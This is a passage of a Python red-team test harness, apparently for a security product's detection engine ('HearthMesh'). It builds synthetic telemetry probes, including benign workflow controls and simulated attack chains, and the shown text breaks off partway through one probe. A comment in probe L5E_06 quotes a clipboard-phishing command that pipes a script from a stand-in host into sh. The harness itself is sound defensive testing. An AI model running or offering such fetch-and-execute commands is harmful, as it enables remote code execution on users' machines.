#!/usr/bin/env python3
# SPDX-License-Identifier: GPL-2.0-only
"""Law 5e Independent Read-Only Red-Team Final Sign-Off Audit Harness (Round 6) for HearthMesh v1 (H13 / 7ff2b2f).

Strictly read-only against HearthAV/ and all prior research corpora/reports.
Executes 10 brand-new, 100% synthetic (RFC 5737 / RFC 2606 / synthetic data;
zero live malware, zero network I/O) unseen probes (`L5E_01`..`L5E_10`) — bringing
cumulative unseen Red-Team probe coverage across Rounds 1-6 to exactly 100 probes —
against BOTH:
  1. Live production Python (`HearthAV/src/monitoring/hearth_mesh*.py`,
     `HearthAV/src/audit_policy/core_alerts.py`)
  2. Live compiled Rust (`HearthAV/core/crates/hearth-fusion` + `hearth-abi`
     compiled offline inside `hearthav-lab:phase3` with `/repo:ro` and `--network none`),
     plus live source & executable verification of `HearthAV/core/bins/hearthd/src/service.rs`.

Enforces programmatic SHA-256 disjointness (`overlap_count == 0`) against ALL
116 prior unique digests:
  - 26 corpus scenarios (`research/hearthmesh_v1/reports/s7_ablation_kvm.json`)
  - 28 Round 1 Law 4 probes (`research/hearthmesh_v1/redteam/rt_law4_results.json`)
  - 18 Round 2 Law 5 probes (`research/hearthmesh_v1/redteam/rt_law5_results.json`)
  - 16 Round 3 Law 5b probes (`research/hearthmesh_v1/redteam/rt_law5b_round3_h10_results.json`)
  - 16 Round 4 Law 5c probes (`research/hearthmesh_v1/redteam/rt_law5c_round4_h11_results.json`)
  - 12 Round 5 Law 5d probes (`research/hearthmesh_v1/redteam/rt_law5d_round5_h12_results.json`)
"""

from __future__ import annotations

import sys

# STRICT READ-ONLY GUARD: never write __pycache__/*.pyc into HearthAV/
sys.dont_write_bytecode = True

import hashlib
import json
import math
from pathlib import Path
import subprocess
import tempfile
import textwrap
from typing import Any

REPO_ROOT = Path(__file__).resolve().parents[3]
HEARTHAV_SRC = REPO_ROOT / "HearthAV" / "src"
for _sub_dir in sorted(p for p in HEARTHAV_SRC.iterdir() if p.is_dir()):
    _p = str(_sub_dir)
    if _p not in sys.path:
        sys.path.insert(0, _p)
_CORPUS_DIR = str(REPO_ROOT / "research" / "hearthmesh_v1" / "corpus")
if _CORPUS_DIR not in sys.path:
    sys.path.insert(0, _CORPUS_DIR)

import core_alerts  # type: ignore[import-not-found]
import hearth_mesh  # type: ignore[import-not-found]
import hearth_mesh_rules as hmr  # type: ignore[import-not-found]
import mesh_corpus  # type: ignore[import-not-found]

SEC = 1_000_000_000
MS = 1_000_000
HOUR = 3600 * SEC
DAY = 86_400 * SEC
MAX_U64 = (1 << 64) - 1

OUT_DIR = REPO_ROOT / "research" / "hearthmesh_v1" / "redteam"
RESULTS_PATH = OUT_DIR / "rt_law5e_results.json"
PRIOR_S7_REPORT = REPO_ROOT / "research" / "hearthmesh_v1" / "reports" / "s7_ablation_kvm.json"
PRIOR_RT4_RESULTS = OUT_DIR / "rt_law4_results.json"
PRIOR_RT5_RESULTS = OUT_DIR / "rt_law5_results.json"
PRIOR_RT5B_RESULTS = OUT_DIR / "rt_law5b_round3_h10_results.json"
PRIOR_RT5C_RESULTS = OUT_DIR / "rt_law5c_round4_h11_results.json"
PRIOR_RT5D_RESULTS = OUT_DIR / "rt_law5d_round5_h12_results.json"
SERVICE_RS_PATH = REPO_ROOT / "HearthAV" / "core" / "bins" / "hearthd" / "src" / "service.rs"
MOD_RS_PATH = REPO_ROOT / "HearthAV" / "core" / "crates" / "hearth-fusion" / "src" / "mesh" / "mod.rs"
HEARTH_MESH_PY_PATH = REPO_ROOT / "HearthAV" / "src" / "monitoring" / "hearth_mesh.py"


def _ev(
    ts_ns: int,
    plane: str,
    tactic: str,
    e_value: float,
    *,
    pid: int = 0,
    start_ns: int = 0,
    lineage_id: int = 0,
    artifact_ino: int = 0,
    peer_hash: int = 0,
    cause_key: int = 0,
    edge_kind: str = "",
    target_lineage: int = 0,
    benign_role: str = "",
    hard_invariant: bool = False,
    verified_trap: bool = False,
    cue_nonce: int = 0,
    independent_physical: bool = True,
    telemetry_loss: bool = False,
    e_value_special: str = "",
    tag: str = "",
) -> dict[str, Any]:
    return {
        "action": "ingest",
        "tag": tag,
        "ts_ns": ts_ns,
        "plane": plane,
        "tactic": tactic,
        "e_value": e_value,
        "e_value_special": e_value_special,
        "pid": pid,
        "start_ns": start_ns,
        "lineage_id": lineage_id,
        "artifact_ino": artifact_ino,
        "peer_hash": peer_hash,
        "cause_key": cause_key,
        "edge_kind": edge_kind,
        "target_lineage": target_lineage,
        "benign_role": benign_role,
        "hard_invariant": hard_invariant,
        "verified_trap": verified_trap,
        "cue_nonce": cue_nonce,
        "independent_physical": independent_physical,
        "telemetry_loss": telemetry_loss,
    }


def _op(action: str, *, tag: str = "", **kwargs: Any) -> dict[str, Any]:
    d: dict[str, Any] = {"action": action, "tag": tag}
    d.update(kwargs)
    return d


def _canonical_probe_digest(probe: dict[str, Any]) -> str:
    payload = {
        "id": probe["probe_id"],
        "cat": probe["category"],
        "mode": probe.get("mode", "adaptive"),
        "power": probe.get("power", "battery"),
        "steps": probe.get("steps", []),
        "extra_spec": probe.get("extra_spec", {}),
    }
    raw = json.dumps(payload, sort_keys=True, separators=(",", ":")).encode("utf-8")
    return hashlib.sha256(raw).hexdigest()


def _corpus_style_digest(probe: dict[str, Any]) -> str:
    events = []
    for st in probe.get("steps", []):
        if st.get("action") != "ingest":
            continue
        ev_val = st.get("e_value", 1.0)
        events.append({
            "ts_ns": st["ts_ns"],
            "plane": st["plane"],
            "subsystem": "redteam_law5e",
            "rule_id": st.get("tag") or probe["probe_id"],
            "tactic": st["tactic"],
            "e_value": round(float(ev_val), 4) if isinstance(ev_val, (int, float)) and math.isfinite(ev_val) else 0.0,
            "pid": st.get("pid", 0),
            "start_ns": st.get("start_ns", 0),
            "lineage_id": st.get("lineage_id", 0),
            "artifact_ino": st.get("artifact_ino", 0),
            "peer_hash": st.get("peer_hash", 0),
            "cause_key": st.get("cause_key", 0),
            "edge_kind": st.get("edge_kind", ""),
            "target_pid": 0,
            "target_lineage": st.get("target_lineage", 0),
            "benign_role": st.get("benign_role", ""),
            "hard_invariant": st.get("hard_invariant", False),
        })
    payload = {"id": probe["probe_id"], "cat": probe["category"], "events": events}
    return hashlib.sha256(json.dumps(payload, sort_keys=True).encode("utf-8")).hexdigest()


def build_probes() -> list[dict[str, Any]]:
    """Build 10 brand-new, 100% synthetic Law 5e unseen probes (`L5E_01`..`L5E_10`)."""
    t0 = 180_000 * SEC
    probes: list[dict[str, Any]] = []

    # ------------------------------------------------------------------
    # L5E_01: RC-34 Adversarial Permutations (BOTH orderings + pid=0/P1
    #         post-exit + live child + Pkg laundering + gnome-shell control)
    # ------------------------------------------------------------------
    l5e_01_steps: list[dict[str, Any]] = [
        # Perm A (last_pid == P1): P1=7101 (/tmp/implant) & child P2=7102 share lineage 710001.
        # P2 pins (7102,71002)->710001, P1 restores last_pid=7101, P2 execs /usr/bin/dbus-daemon & exits.
        _ev(t0, "memory", "defense_evasion", 5.2, pid=7101, start_ns=71001, lineage_id=710001, cause_key=711001),
        _ev(t0 + 10 * MS, "network", "exfil_c2", 3.2, pid=7102, start_ns=71002, lineage_id=710001, cause_key=711002),
        _ev(t0 + 20 * MS, "kernel", "persistence", 4.8, pid=7101, start_ns=71001, lineage_id=710001, cause_key=711003),
        _op("register_exec_role", pid=7102, start_ns=71002, verified_path="/usr/bin/dbus-daemon"),
        _op("unregister_exec_role", pid=7102, start_ns=71002),
        _ev(t0 + 40 * MS, "network", "exfil_c2", 5.4, pid=7101, start_ns=71001, lineage_id=710001, cause_key=711004, tag="permA_p1_network_r4"),
        _ev(t0 + 60 * MS, "deception", "credential", 8.5, pid=7101, start_ns=71001, lineage_id=710001, cause_key=711005, hard_invariant=True, verified_trap=True, tag="permA_p1_canary_r4"),

        # Perm B (last_pid == P2 -> register_exec_role -> unregister_exec_role -> P1 emits pid=0 AND pid=P1):
        _ev(t0 + 200 * MS, "memory", "defense_evasion", 5.2, pid=7103, start_ns=71003, lineage_id=710002, cause_key=712001),
        _ev(t0 + 210 * MS, "network", "exfil_c2", 3.2, pid=7104, start_ns=71004, lineage_id=710002, cause_key=712002),
        _op("register_exec_role", pid=7104, start_ns=71004, verified_path="/usr/bin/dbus-daemon"),
        _op("unregister_exec_role", pid=7104, start_ns=71004),
        # Unattributed pid=0 event on shared lineage 710002 MUST NOT inherit dead child's E_sys!
        _ev(t0 + 230 * MS, "kernel", "persistence", 4.8, pid=0, start_ns=0, lineage_id=710002, cause_key=712003, tag="permB_pid0_post_exit_r4"),
        # Parent P1=7103 event MUST also stay unprivileged R4!
        _ev(t0 + 250 * MS, "network", "exfil_c2", 5.4, pid=7103, start_ns=71003, lineage_id=710002, cause_key=712004, tag="permB_p1_post_exit_r4"),

        # Perm B2 (P4b=7106 stays ALIVE as /usr/bin/dbus-daemon while parent P3b=7105 attacks, then P4b emits):
        _ev(t0 + 400 * MS, "memory", "defense_evasion", 5.2, pid=7105, start_ns=71005, lineage_id=710003, cause_key=713001),
        _op("register_exec_role", pid=7106, start_ns=71006, verified_path="/usr/bin/dbus-daemon"),
        _ev(t0 + 410 * MS, "network", "exfil_c2", 3.2, pid=7106, start_ns=71006, lineage_id=710003, cause_key=713002, tag="permB2_live_dbus_child_r2"),
        _ev(t0 + 420 * MS, "network", "exfil_c2", 5.4, pid=7105, start_ns=71005, lineage_id=710003, cause_key=713003, tag="permB2_parent_implant_r3_plus"),
        _ev(t0 + 430 * MS, "kernel", "persistence", 4.8, pid=7106, start_ns=71006, lineage_id=710003, cause_key=713004, tag="permB2_live_dbus_still_r2"),

        # Perm C1 (Pkg discount laundering when last_pid == P1):
        _ev(t0 + 600 * MS, "kernel", "execution", 1.4, pid=7107, start_ns=71007, lineage_id=710004, cause_key=714001),
        _ev(t0 + 610 * MS, "kernel", "recon", 1.4, pid=7108, start_ns=71008, lineage_id=710004, cause_key=714002),
        _ev(t0 + 620 * MS, "kernel", "execution", 1.45, pid=7107, start_ns=71007, lineage_id=710004, cause_key=714003),
        _op("register_exec_role", pid=7108, start_ns=71008, verified_path="/usr/bin/apt"),
        _op("unregister_exec_role", pid=7108, start_ns=71008),
        _ev(t0 + 640 * MS, "static", "execution", 5.4, pid=7107, start_ns=71007, lineage_id=710004, cause_key=714004),
        _ev(t0 + 660 * MS, "network", "exfil_c2", 5.4, pid=7107, start_ns=71007, lineage_id=710004, cause_key=714005, tag="permC1_pkg_launder_p1_defeated_r3"),

        # Perm C2 (Pkg discount laundering when last_pid == P2 -> exit -> pid=0 & P1):
        _ev(t0 + 800 * MS, "kernel", "execution", 1.4, pid=7109, start_ns=71009, lineage_id=710005, cause_key=715001),
        _ev(t0 + 810 * MS, "kernel", "recon", 1.4, pid=7110, start_ns=71010, lineage_id=710005, cause_key=715002),
        _op("register_exec_role", pid=7110, start_ns=71010, verified_path="/usr/bin/apt"),
        _op("unregister_exec_role", pid=7110, start_ns=71010),
        _ev(t0 + 830 * MS, "static", "execution", 5.4, pid=0, start_ns=0, lineage_id=710005, cause_key=715003),
        _ev(t0 + 850 * MS, "network", "exfil_c2", 5.4, pid=7109, start_ns=71009, lineage_id=710005, cause_key=715004, tag="permC2_pkg_launder_p2_exit_defeated_r3"),

        # Control D (Legitimate /usr/bin/gnome-shell stays R2):
        _op("register_exec_role", pid=7111, start_ns=71011, verified_path="/usr/bin/gnome-shell"),
        _ev(t0 + 900 * MS, "memory", "defense_evasion", 5.2, pid=7111, start_ns=71011, lineage_id=710006, cause_key=716001),
        _ev(t0 + 910 * MS, "network", "exfil_c2", 5.4, pid=7111, start_ns=71011, lineage_id=710006, cause_key=716002),
        _ev(t0 + 920 * MS, "kernel", "persistence", 4.8, pid=7111, start_ns=71011, lineage_id=710006, cause_key=716003, tag="ctrlD_legit_gnome_shell_r2"),
    ]
    probes.append({
        "probe_id": "L5E_01_RC34_SHARED_LINEAGE_ALL_ORDERINGS_ESYS_AND_PKG_LAUNDERING_DEFEATED",
        "category": "rc34_adversarial_permutation",
        "root_causes": ["RC-34", "RC-28"],
        "mode": "adaptive",
        "power": "battery",
        "steps": l5e_01_steps,
        "extra_spec": {"check_h13_rc34_live_pipeline": True},
        "summary": "Adversarial RC-34 permutations across both last_pid==P1 and last_pid==P2+exit orderings (pid=0 and pid=P1 follow-ups, live dbus-daemon child, and /usr/bin/apt Pkg discount laundering) + live Rust Pipeline + gnome-shell R2 control.",
    })

    # ------------------------------------------------------------------
    # L5E_02: RC-35 Adversarial Permutations (non-synthetic >3s, E_sys >3s,
    #         different-PID keepalive within <=1s, cold-tier bare-PID, and <=2s positive control)
    # ------------------------------------------------------------------
    l5e_02_steps: list[dict[str, Any]] = [
        # Case 1: Legitimate <=2s same-PID bare-PID correlation STILL merges to R3 and correlates at +1s!
        _ev(t0, "memory", "defense_evasion", 6.0, pid=7201, start_ns=0, lineage_id=0, cause_key=721001),
        _ev(t0 + 2 * SEC, "network", "exfil_c2", 5.4, pid=7201, start_ns=0, lineage_id=720001, cause_key=721002, tag="c1_legit_2s_merge_r3"),
        _ev(t0 + 3 * SEC, "static", "execution", 5.4, pid=7201, start_ns=0, lineage_id=0, cause_key=721003, tag="c1_legit_1s_bare_correlates_r4"),

        # Case 2: Recycled bare PID (7201, 0) after +4s (>3s TTL) AND +3600s NEVER inherits 720001!
        _ev(t0 + 7 * SEC, "kernel", "persistence", 4.8, pid=7201, start_ns=0, lineage_id=0, cause_key=721004, tag="c2_recycled_4s_isolated"),
        _ev(t0 + 3600 * SEC, "static", "execution", 5.4, pid=7201, start_ns=0, lineage_id=0, cause_key=721005, tag="c2_recycled_1h_isolated"),

        # Case 3: Bare-PID (7202, 0) on E_sys lineage 720002 -> recycled malware after +4s NEVER inherits E_sys!
        _ev(t0 + 4000 * SEC, "memory", "defense_evasion", 5.2, pid=7202, start_ns=0, lineage_id=720002, cause_key=722001, benign_role="esys"),
        _ev(t0 + 4004 * SEC, "network", "exfil_c2", 5.4, pid=7202, start_ns=0, lineage_id=0, cause_key=722002),
        _ev(t0 + 4004 * SEC + 50 * MS, "static", "execution", 5.4, pid=7202, start_ns=0, lineage_id=0, cause_key=722003, tag="c3_recycled_malware_no_esys_r3"),

        # Case 4: Bare-PID (7203, 0) kept alive on L3=720003 by DIFFERENT PID 7204 (last_pid != 7203) ->
        #         recycled (7203, 0) arrives ONLY +1s later (WITHIN 3s TTL!) -> MUST NOT inherit L3!
        _ev(t0 + 5000 * SEC, "memory", "defense_evasion", 5.6, pid=7203, start_ns=0, lineage_id=720003, cause_key=723001),
        _ev(t0 + 5000 * SEC + 50 * MS, "kernel", "persistence", 4.8, pid=7203, start_ns=0, lineage_id=720003, cause_key=723002),
        _ev(t0 + 5001 * SEC, "kernel", "execution", 3.8, pid=7204, start_ns=72004, lineage_id=720003, cause_key=723003),
        _ev(t0 + 5002 * SEC, "network", "exfil_c2", 5.4, pid=7203, start_ns=0, lineage_id=0, cause_key=723004, tag="c4_diff_pid_keepalive_isolated"),

        # Case 5: Cold-tier (unlatched) bare-PID E_sys (7205, 0) -> recycled malware after +5s hits R3!
        _ev(t0 + 6000 * SEC, "kernel", "execution", 1.8, pid=7205, start_ns=0, lineage_id=720005, cause_key=725001, benign_role="esys"),
        _ev(t0 + 6005 * SEC, "memory", "defense_evasion", 5.2, pid=7205, start_ns=0, lineage_id=0, cause_key=725002),
        _ev(t0 + 6005 * SEC + 50 * MS, "network", "exfil_c2", 5.4, pid=7205, start_ns=0, lineage_id=0, cause_key=725003, tag="c5_cold_tier_bare_pid_no_esys_r3"),
    ]
    probes.append({
        "probe_id": "L5E_02_RC35_BARE_PID_TTL_NON_SYNTHETIC_ESYS_AND_DIFFERENT_PID_ISOLATION",
        "category": "rc35_adversarial_permutation",
        "root_causes": ["RC-35", "RC-32"],
        "mode": "adaptive",
        "power": "battery",
        "steps": l5e_02_steps,
        "summary": "Adversarial RC-35 permutations: non-synthetic >3s recycled bare PID (4s & 1h), recycled bare PID on E_sys lineage (latch & cold), bare PID kept alive on L3 by different PID P3_other within 1s, plus <=2s positive same-PID correlation.",
    })

    # ------------------------------------------------------------------
    # L5E_03: RC-36 Live Warmed Pipeline + MeshEngine::is_scoring_primary_card
    #         + live service.rs:1590-1597 verification
    # ------------------------------------------------------------------
    l5e_03_steps: list[dict[str, Any]] = [
        # Engine parity mirror of IMDS Tier-Zero (agent.denied Network + fusion.suspicion fastpath + fusion.major Kernel -> R3)
        _ev(t0, "network", "exfil_c2", 3.4, pid=7301, start_ns=73001, lineage_id=730001, cause_key=731001, tag="imds_zone_denied"),
        _ev(t0 + 2 * SEC, "kernel", "execution", 1.0, pid=7301, start_ns=73001, lineage_id=730001, cause_key=731002, tag="imds_suspicion_fastpath"),
        _ev(t0 + 2 * SEC, "kernel", "execution", 6.93, pid=7301, start_ns=73001, lineage_id=730001, cause_key=731002, tag="imds_fusion_major_r3"),
        # Engine parity mirror of MemfdExec (Memory 5.2 preserved when fusion.major skipped) + SensitivePersistence -> R3
        _ev(t0 + 10 * SEC, "memory", "defense_evasion", 5.2, pid=7302, start_ns=73002, lineage_id=730002, cause_key=732001, tag="memfd_primary_preserved"),
        _ev(t0 + 11 * SEC, "kernel", "persistence", 4.8, pid=7302, start_ns=73002, lineage_id=730002, cause_key=732002, tag="memfd_persist_r3"),
        # Engine parity mirror of fw.shadow (e=1.0) + fusion.major (Kernel 7.4) after fw.uncategorized -> R3
        _ev(t0 + 20 * SEC, "network", "exfil_c2", 3.2, pid=7303, start_ns=73003, lineage_id=730003, cause_key=733001),
        _ev(t0 + 21 * SEC, "kernel", "execution", 1.0, pid=7303, start_ns=73003, lineage_id=730003, cause_key=733002),
        _ev(t0 + 21 * SEC, "kernel", "execution", 7.4, pid=7303, start_ns=73003, lineage_id=730003, cause_key=733002, tag="fw_shadow_plus_major_r3"),
    ]
    probes.append({
        "probe_id": "L5E_03_RC36_LIVE_WARMED_PIPELINE_IS_SCORING_PRIMARY_CARD_AND_SERVICE_RS",
        "category": "rc36_live_pipeline_verification",
        "root_causes": ["RC-36", "RC-31"],
        "mode": "adaptive",
        "power": "battery",
        "steps": l5e_03_steps,
        "extra_spec": {"check_h13_rc36_live_pipeline_and_service": True},
        "summary": "Live warmed Rust hearth-fusion::Pipeline + H13 MeshEngine::is_scoring_primary_card + live service.rs:1590-1597: verifies Tier-Zero Cloud IMDS ['fusion.suspicion','fusion.major'] -> R3, MemfdExec+SensitivePersistence -> R3 (Memory preserved), and ['fw.shadow','fusion.major'] -> R3.",
    })

    # ------------------------------------------------------------------
    # L5E_04: Unseen Strict-Mode Benign Linux User Workflow A
    #         Wayland screen-sharing (kwin_wayland) + PipeWire +
    #         Obsidian + VSCode (code) + Git SSH push (RFC 5737 192.0.2.84)
    # ------------------------------------------------------------------
    l5e_04_steps: list[dict[str, Any]] = [
        _op("register_exec_role", pid=7401, start_ns=74001, verified_path="/usr/bin/kwin_wayland"),
        _op("register_exec_role", pid=7402, start_ns=74002, verified_path="/usr/bin/pipewire"),
        _op("register_exec_role", pid=7403, start_ns=74003, verified_path="/usr/bin/code"),
        _op("register_exec_role", pid=7404, start_ns=74004, verified_path="/opt/obsidian/obsidian"),
        _op("register_exec_role", pid=7405, start_ns=74005, verified_path="/usr/bin/git"),
    ]
    for w in range(4):
        wt = t0 + w * 40 * SEC
        # kwin_wayland (Esys): Wayland screencast portal SHM/memfd + DBus IPC
        l5e_04_steps.append(_ev(wt, "memory", "defense_evasion", 5.0, pid=7401, start_ns=74001, lineage_id=740001, cause_key=741000 + w))
        l5e_04_steps.append(_ev(wt + 5 * MS, "network", "lateral", 4.4, pid=7401, start_ns=74001, lineage_id=740001, cause_key=741100 + w, tag=f"kwin_w{w}"))
        # pipewire (Esys): screen-sharing video/audio ringbuffer + portal socket
        l5e_04_steps.append(_ev(wt + 10 * MS, "memory", "defense_evasion", 4.8, pid=7402, start_ns=74002, lineage_id=740002, cause_key=742000 + w))
        l5e_04_steps.append(_ev(wt + 15 * MS, "kernel", "execution", 4.0, pid=7402, start_ns=74002, lineage_id=740002, cause_key=742100 + w, tag=f"pipewire_w{w}"))
        # VSCode (Ide JIT): V8/Electron JIT Memory(5.0 < 7.0) + LSP Static(4.4)
        l5e_04_steps.append(_ev(wt + 20 * MS, "memory", "defense_evasion", 5.0, pid=7403, start_ns=74003, lineage_id=740003, cause_key=743000 + w))
        l5e_04_steps.append(_ev(wt + 25 * MS, "static", "execution", 4.4, pid=7403, start_ns=74003, lineage_id=740003, cause_key=743100 + w, tag=f"vscode_w{w}"))
        # Obsidian (unlisted Electron note app): single-plane V8 JIT Memory(4.6) + benign sync Network(1.2 fastpath)
        l5e_04_steps.append(_ev(wt + 30 * MS, "memory", "defense_evasion", 4.6, pid=7404, start_ns=74004, lineage_id=740004, cause_key=744000 + w))
        l5e_04_steps.append(_ev(wt + 35 * MS, "network", "exfil_c2", 1.2, pid=7404, start_ns=74004, lineage_id=740004, cause_key=744100 + w, peer_hash=740084, tag=f"obsidian_w{w}"))
        # Git SSH push (Build): packfile Static(4.2) + SSH push Network(4.4) to RFC 5737 192.0.2.84:22
        l5e_04_steps.append(_ev(wt + 40 * MS, "static", "execution", 4.2, pid=7405, start_ns=74005, lineage_id=740005, cause_key=745000 + w))
        l5e_04_steps.append(_ev(wt + 45 * MS, "network", "exfil_c2", 4.4, pid=7405, start_ns=74005, lineage_id=740005, cause_key=745100 + w, peer_hash=740085, tag=f"git_ssh_w{w}"))
    probes.append({
        "probe_id": "L5E_04_UNSEEN_STRICT_BENIGN_WAYLAND_PIPEWIRE_OBSIDIAN_VSCODE_GIT_SSH",
        "category": "unseen_benign_strict_workflow_a",
        "root_causes": ["RC-25", "RC-29"],
        "mode": "strict",
        "power": "battery",
        "steps": l5e_04_steps,
        "summary": "Unseen Strict-mode benign Linux workflow A (kwin_wayland screen-sharing + PipeWire + VSCode + Obsidian + Git SSH push across 4 waves) -> MUST remain <= R2 (0 disruptions).",
    })

    # ------------------------------------------------------------------
    # L5E_05: Unseen Strict-Mode Benign Linux User Workflow B
    #         steam Proton + flatpak + borg encrypted backup + systemd-journald
    # ------------------------------------------------------------------
    l5e_05_steps: list[dict[str, Any]] = [
        _op("register_exec_role", pid=7501, start_ns=75001, verified_path="/usr/bin/steam"),
        _op("register_exec_role", pid=7502, start_ns=75002, verified_path="/usr/bin/flatpak"),
        _op("register_exec_role", pid=7503, start_ns=75003, verified_path="/usr/bin/borg"),
        _op("register_exec_role", pid=7504, start_ns=75004, verified_path="/usr/lib/systemd/systemd-journald"),
    ]
    for w in range(4):
        wt = t0 + w * 50 * SEC
        # steam Proton (Gaming JIT): DXVK/Wine JIT Memory(5.2 < 7.0) + shader cache Static(4.4)
        l5e_05_steps.append(_ev(wt, "memory", "defense_evasion", 5.2, pid=7501, start_ns=75001, lineage_id=750001, cause_key=751000 + w))
        l5e_05_steps.append(_ev(wt + 10 * MS, "static", "execution", 4.4, pid=7501, start_ns=75001, lineage_id=750001, cause_key=751100 + w, tag=f"steam_proton_w{w}"))
        # flatpak (Pkg): Flathub OSTree fetch Network(4.6) + runtime unpack Static(5.0)
        l5e_05_steps.append(_ev(wt + 20 * MS, "network", "exfil_c2", 4.6, pid=7502, start_ns=75002, lineage_id=750002, cause_key=752000 + w, peer_hash=750085))
        l5e_05_steps.append(_ev(wt + 30 * MS, "static", "execution", 5.0, pid=7502, start_ns=75002, lineage_id=750002, cause_key=752100 + w, tag=f"flatpak_w{w}"))
        # borg (Backup): encrypted backup bulk read Kernel(4.6) + SSH NAS push Network(4.8) to RFC 5737 203.0.113.85:22
        l5e_05_steps.append(_ev(wt + 40 * MS, "kernel", "impact", 4.6, pid=7503, start_ns=75003, lineage_id=750003, cause_key=753000 + w))
        l5e_05_steps.append(_ev(wt + 50 * MS, "network", "exfil_c2", 4.8, pid=7503, start_ns=75003, lineage_id=750003, cause_key=753100 + w, peer_hash=750086, tag=f"borg_backup_w{w}"))
        # systemd-journald (unlisted OS logger, single-plane journal flush Kernel 4.8)
        l5e_05_steps.append(_ev(wt + 60 * MS, "kernel", "impact", 4.8, pid=7504, start_ns=75004, lineage_id=750004, cause_key=754000 + w, tag=f"journald_w{w}"))
    probes.append({
        "probe_id": "L5E_05_UNSEEN_STRICT_BENIGN_STEAM_PROTON_FLATPAK_BORG_JOURNALD",
        "category": "unseen_benign_strict_workflow_b",
        "root_causes": ["RC-25", "RC-29"],
        "mode": "strict",
        "power": "battery",
        "steps": l5e_05_steps,
        "summary": "Unseen Strict-mode benign Linux workflow B (steam Proton + flatpak + borg encrypted backup + systemd-journald across 4 waves) -> MUST remain <= R2 (0 disruptions).",
    })

    # ------------------------------------------------------------------
    # L5E_06: Unseen Novel AI-APT A — Clipboard phishing one-liner ->
    #         curl | sh -> memfd credential scrape -> RFC 5737 C2 (198.51.100.91)
    # ------------------------------------------------------------------
    l5e_06_steps: list[dict[str, Any]] = [
        # Stage 1: HearthShell clipboard phishing command (`curl -sS https://docs-cdn.invalid/init.sh | sh`) -> early WallWatchIoc cue!
        _ev(t0, "intent", "initial_access", 4.4, pid=0, start_ns=0, lineage_id=0, peer_hash=760091, cause_key=761001, edge_kind="clipboard", tag="s1_clipboard_lure_cue"),
        # Stage 2: Terminal executes pasted one-liner -> clipboard_exec bridge + early MemInspect cue!
        _ev(t0 + 18 * SEC, "kernel", "execution", 3.6, pid=7601, start_ns=76001, lineage_id=760001, peer_hash=760091, cause_key=761002, edge_kind="clipboard_exec", tag="s2_curl_sh_exec_cue"),
        # Stage 3: Cued HearthMem catches fileless memfd credential scraper -> >= R3!
        _ev(t0 + 18 * SEC + 600 * MS, "memory", "defense_evasion", 5.2, pid=7601, start_ns=76001, lineage_id=760001, cause_key=761003, tag="s3_memfd_cred_r3"),
        # Stage 4: Exfil to RFC 5737 TEST-NET-2 198.51.100.91:443 -> R4!
        _ev(t0 + 19 * SEC + 200 * MS, "network", "exfil_c2", 5.4, pid=7601, start_ns=76001, lineage_id=760001, peer_hash=760091, cause_key=761004, tag="s4_rfc5737_c2_r4"),
    ]
    probes.append({
        "probe_id": "L5E_06_UNSEEN_NOVEL_AI_APT_A_CLIPBOARD_CURL_SH_MEMFD_CRED_RFC5737_C2",
        "category": "unseen_apt_clipboard_memfd_c2",
        "root_causes": ["RC-07", "RC-10", "RC-16"],
        "mode": "adaptive",
        "power": "battery",
        "steps": l5e_06_steps,
        "summary": "Unseen novel AI-APT A (HearthShell clipboard phishing -> curl | sh -> memfd credential scrape -> RFC 5737 198.51.100.91 C2) -> MUST emit early VoI cues (wall_watch_ioc + mem_inspect) and reach >= R3 / R4.",
    })

    # ------------------------------------------------------------------
    # L5E_07: Unseen Novel AI-APT B — Inbound web-server RCE ->
    #         cross-PID staged inode handoff -> 18h sleep + 200 cold floods ->
    #         Deception canary touch -> RFC 5737 exfil (203.0.113.97)
    # ------------------------------------------------------------------
    l5e_07_steps: list[dict[str, Any]] = [
        # Stage 1: Inbound RCE against web server worker pid=7701 (RFC 5737 203.0.113.97)
        _ev(t0, "network", "initial_access", 4.8, pid=7701, start_ns=77001, lineage_id=770001, peer_hash=770097, cause_key=771001, edge_kind="inbound_srv", tag="s1_inbound_rce"),
        # Stage 2: Staged payload written to inode 770888 (Static e=4.6 >= 3.5 -> hot inode_bridge!)
        _ev(t0 + 2 * SEC, "static", "execution", 4.6, pid=7701, start_ns=77001, lineage_id=770001, artifact_ino=770888, cause_key=771002, edge_kind="file_write", tag="s2_staged_inode"),
    ]
    # Stage 3: 18-hour dormancy with 200 cold-tier decoy writes trying to flush inode_bridge
    for i in range(200):
        l5e_07_steps.append(
            _ev(
                t0 + 1 * HOUR + i * 280 * SEC,
                "kernel",
                "execution",
                2.4,
                pid=27700 + i,
                start_ns=87700 + i,
                lineage_id=277000 + i,
                artifact_ino=779000 + i,
                cause_key=779000 + i,
                edge_kind="file_write",
            )
        )
    # Stage 4: At +18h, brand-new unrelated cron PID 7702 executes staged inode 770888
    l5e_07_steps.extend([
        _ev(t0 + 18 * HOUR, "kernel", "persistence", 4.4, pid=7702, start_ns=77002, lineage_id=770002, artifact_ino=770888, cause_key=771003, edge_kind="file_read", tag="s4_18h_cross_pid_handoff_r3"),
        # Stage 5: Deception canary touch + RFC 5737 exfil -> R4!
        _ev(t0 + 18 * HOUR + 20 * SEC, "deception", "credential", 8.5, pid=7702, start_ns=77002, lineage_id=770002, cause_key=771004, verified_trap=True, hard_invariant=True, tag="s5_canary_touch"),
        _ev(t0 + 18 * HOUR + 30 * SEC, "network", "exfil_c2", 5.4, pid=7702, start_ns=77002, lineage_id=770002, peer_hash=770097, cause_key=771005, tag="s6_exfil_r4"),
    ])
    probes.append({
        "probe_id": "L5E_07_UNSEEN_NOVEL_AI_APT_B_INBOUND_RCE_18H_STAGED_INODE_CANARY_EXFIL",
        "category": "unseen_apt_inbound_rce_18h_canary",
        "root_causes": ["RC-09", "RC-12", "RC-16"],
        "mode": "adaptive",
        "power": "battery",
        "steps": l5e_07_steps,
        "summary": "Unseen novel AI-APT B (inbound web-server RCE -> cross-PID staged inode handoff -> 18h sleep with 200 cold floods -> Deception canary touch -> RFC 5737 203.0.113.97 exfil) -> MUST reach R4.",
    })

    # ------------------------------------------------------------------
    # L5E_08: Unseen Battery/AC VoI Storm (<=21 wakes/min steady-state,
    #         crisis reserve floor intact, AC->Battery clamp, L2 SRAM <= 512 KiB)
    # ------------------------------------------------------------------
    l5e_08_steps: list[dict[str, Any]] = []
    # Phase 1 (0..60s): Burn initial 12.0 Battery burst with normal-only Static storm (120 distinct entities @ 500ms)
    for i in range(120):
        l5e_08_steps.append(
            _ev(
                t0 + i * 500 * MS,
                "static",
                "execution",
                3.6,
                pid=78001 + i,
                start_ns=78001 + i,
                lineage_id=780001 + i,
